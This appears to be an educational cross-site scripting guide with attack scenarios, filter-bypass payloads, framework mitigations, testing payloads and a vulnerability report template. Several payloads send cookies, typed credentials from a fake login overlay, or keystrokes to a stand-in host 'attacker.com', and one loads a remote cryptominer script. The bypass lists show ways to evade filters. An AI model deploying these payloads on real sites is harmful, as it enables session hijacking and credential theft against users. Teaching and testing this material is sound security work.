# XSS Attack Examples and Scenarios

## Real-World Attack Scenarios

### Scenario 1: Session Hijacking

**Vulnerability**: Reflected XSS in search functionality

**Attack Vector**:
```html
http://vulnerable-site.com/search?q=<script>
fetch('http://attacker.com/steal?cookie=' + document.cookie)
</script>
```

**Impact**: Attacker steals session cookie and impersonates the user

**Mitigation**:
```python
# Python/Flask
from flask import request, escape

@app.route('/search')
def search():
    query = escape(request.args.get('q', ''))
    return render_template('search.html', query=query)
```

---

### Scenario 2: Defacement

**Vulnerability**: Stored XSS in comment system

**Attack Payload**:
```html
<script>
document.body.innerHTML = '<h1>Site Hacked!</h1><img src="hacker.jpg">';
</script>
```

**Impact**: All users see defaced content when viewing the page

**Mitigation**:
```javascript
// Node.js with sanitization
const createDOMPurify = require('dompurify');
const { JSDOM } = require('jsdom');

const window = new JSDOM('').window;
const DOMPurify = createDOMPurify(window);

app.post('/comment', (req, res) => {
    const clean = DOMPurify.sanitize(req.body.comment);
    db.saveComment(clean);
});
```

---

### Scenario 3: Credential Theft

**Vulnerability**: XSS on login page

**Attack Payload**:
```html
<script>
// Create fake login form overlay
const overlay = document.createElement('div');
overlay.innerHTML = `
    <div style="position:fixed; top:0; left:0; width:100%; height:100%; background:white; z-index:9999;">
        <form onsubmit="steal(event)">
            <h2>Session Expired - Please Login Again</h2>
            <input type="text" id="user" placeholder="Username">
            <input type="password" id="pass" placeholder="Password">
            <button type="submit">Login</button>
        </form>
    </div>
`;
document.body.appendChild(overlay);

function steal(e) {
    e.preventDefault();
    const user = document.getElementById('user').value;
    const pass = document.getElementById('pass').value;
    fetch('http://attacker.com/steal', {
        method: 'POST',
        body: JSON.stringify({user, pass})
    });
}
</script>
```

**Impact**: Users unknowingly submit credentials to attacker

---

### Scenario 4: Keylogger

**Vulnerability**: Stored XSS with persistent execution

**Attack Payload**:
```html
<script>
document.addEventListener('keypress', function(e) {
    fetch('http://attacker.com/log?key=' + e.key);
});
</script>
```

**Impact**: All keystrokes captured and sent to attacker

---

### Scenario 5: Cryptocurrency Mining

**Vulnerability**: Stored XSS on popular forum

**Attack Payload**:
```html
<script src="http://attacker.com/cryptominer.js"></script>
```

**Impact**: Visitors' CPU used for cryptocurrency mining

---

## Context-Specific Examples

### HTML Context

```html
<!-- Vulnerable Code -->
<div>Welcome, USERNAME_INPUT</div>

<!-- Attack -->
<div>Welcome, <script>alert('XSS')</script></div>

<!-- Fix -->
<div>Welcome, &lt;script&gt;alert('XSS')&lt;/script&gt;</div>
```

### Attribute Context

```html
<!-- Vulnerable Code -->
<input value="USER_INPUT">

<!-- Attack -->
<input value="" onload="alert('XSS')" x="">

<!-- Fix -->
<input value="&quot; onload=&quot;alert('XSS')&quot; x=&quot;">
```

### JavaScript String Context

```javascript
// Vulnerable Code
var name = 'USER_INPUT';

// Attack
var name = ''; alert('XSS'); //';

// Fix - Use JSON encoding
var name = <?php echo json_encode($userInput); ?>;
```

### URL Context

```html
<!-- Vulnerable Code -->
<a href="USER_INPUT">Link</a>

<!-- Attack -->
<a href="javascript:alert('XSS')">Link</a>

<!-- Fix - Validate protocol -->
<?php
$url = filter_var($userInput, FILTER_VALIDATE_URL);
if ($url && (strpos($url, 'http://') === 0 || strpos($url, 'https://') === 0)) {
    echo '<a href="' . htmlspecialchars($url) . '">Link</a>';
}
?>
```

## Filter Bypass Examples

### Bypass 1: Case Manipulation

```html
<!-- Blocked -->
<script>alert('XSS')</script>

<!-- Bypass -->
<ScRiPt>alert('XSS')</sCrIpT>
```

### Bypass 2: Tag Nesting

```html
<!-- Blocked -->
<script>alert('XSS')</script>

<!-- Bypass -->
<scr<script>ipt>alert('XSS')</scr</script>ipt>
```

### Bypass 3: Encoding

```html
<!-- Blocked -->
<img src=x onerror=alert('XSS')>

<!-- Bypass (HTML entities) -->
<img src=x onerror="&#97;&#108;&#101;&#114;&#116;&#40;&#39;&#88;&#83;&#83;&#39;&#41;">

<!-- Bypass (Unicode) -->
<img src=x onerror="\u0061\u006C\u0065\u0072\u0074('XSS')">
```

### Bypass 4: Alternative Tags

```html
<!-- If <script> is blocked -->
<img src=x onerror=alert('XSS')>
<svg onload=alert('XSS')>
<body onload=alert('XSS')>
<iframe src="javascript:alert('XSS')">
<details ontoggle=alert('XSS') open>
```

### Bypass 5: Alternative Events

```html
<!-- If onerror is blocked -->
<img src=x onload=alert('XSS')>
<img src=x onmouseover=alert('XSS')>
<img src=x onclick=alert('XSS')>
<img src=x onwheel=alert('XSS')>
```

### Bypass 6: No Parentheses

```html
<!-- If () is blocked -->
<script>onerror=alert;throw 1</script>
<script>{onerror=alert}throw 1</script>
```

### Bypass 7: No Quotes

```html
<!-- If quotes are blocked -->
<script>alert(String.fromCharCode(88,83,83))</script>
<script>alert(/XSS/)</script>
```

## Framework-Specific Examples

### React

```jsx
// ❌ VULNERABLE
function Comment({ text }) {
    return <div dangerouslySetInnerHTML={{__html: text}} />;
}

// ✅ SAFE
function Comment({ text }) {
    return <div>{text}</div>;
}

// ✅ SAFER (if HTML is needed)
import DOMPurify from 'dompurify';

function Comment({ text }) {
    const clean = DOMPurify.sanitize(text);
    return <div dangerouslySetInnerHTML={{__html: clean}} />;
}
```

### Angular

```typescript
// ❌ VULNERABLE
@Component({
    template: '<div [innerHTML]="userContent"></div>'
})
export class UnsafeComponent {
    userContent: string;
}

// ✅ SAFE
import { DomSanitizer } from '@angular/platform-browser';

@Component({
    template: '<div [innerHTML]="safeContent"></div>'
})
export class SafeComponent {
    safeContent: SafeHtml;

    constructor(private sanitizer: DomSanitizer) {
        this.safeContent = this.sanitizer.sanitize(
            SecurityContext.HTML,
            userInput
        );
    }
}
```

### Vue.js

```vue
<!-- ❌ VULNERABLE -->
<template>
    <div v-html="userContent"></div>
</template>

<!-- ✅ SAFE -->
<template>
    <div>{{ userContent }}</div>
</template>

<!-- ✅ SAFER (if HTML is needed) -->
<template>
    <div v-html="sanitizedContent"></div>
</template>

<script>
import DOMPurify from 'dompurify';

export default {
    computed: {
        sanitizedContent() {
            return DOMPurify.sanitize(this.userContent);
        }
    }
}
</script>
```

## Testing Payloads

### Basic Detection

```html
<!-- Simple alert -->
<script>alert('XSS')</script>

<!-- Confirm dialog -->
<script>confirm('XSS')</script>

<!-- Image-based -->
<img src=x onerror=alert(1)>

<!-- SVG-based -->
<svg onload=alert(1)>
```

### Advanced Detection

```html
<!-- Polyglot (works in multiple contexts) -->
javascript:"/*'/*`/*--></noscript></title></textarea></style></template></noembed></script><html \" onmouseover=/*&lt;svg/*/onload=alert()//>

<!-- DOM-based -->
<script>eval(location.hash.slice(1))</script>

<!-- Blind XSS callback -->
<script>fetch('http://attacker.com/xss?origin=' + window.location)</script>
```

## Impact Assessment Matrix

| Vulnerability | Exploitability | Impact | Risk Level |
|--------------|----------------|---------|------------|
| Reflected XSS (requires user interaction) | Medium | High | High |
| Stored XSS (auto-executes) | Low | Critical | Critical |
| DOM XSS (client-side) | Medium | High | High |
| Blind XSS (admin context) | Low | Critical | Critical |

## Remediation Priority

1. **Critical**: Stored XSS, Blind XSS in admin panels
2. **High**: Reflected XSS on login/payment pages
3. **Medium**: Reflected XSS on public pages
4. **Low**: XSS requiring complex user interaction

## Reporting Template

```markdown
# XSS Vulnerability Report

## Summary
Brief description of the vulnerability

## Severity
High / Medium / Low

## Affected Endpoint
URL and parameter

## Steps to Reproduce
1. Navigate to [URL]
2. Enter payload: [PAYLOAD]
3. Observe script execution

## Proof of Concept
[Screenshot or video]

## Payload
```html
<script>alert('XSS')</script>
```

## Impact
What an attacker could do with this vulnerability

## Remediation
Specific fix recommendations

## References
- OWASP XSS Guide
- CWE-79
```

## Practice Resources

- **XSS Game**: https://xss-game.appspot.com/
- **DVWA**: Damn Vulnerable Web Application
- **WebGoat**: OWASP WebGoat Project
- **Hack The Box**: Web challenges
- **PortSwigger Academy**: Free XSS labs
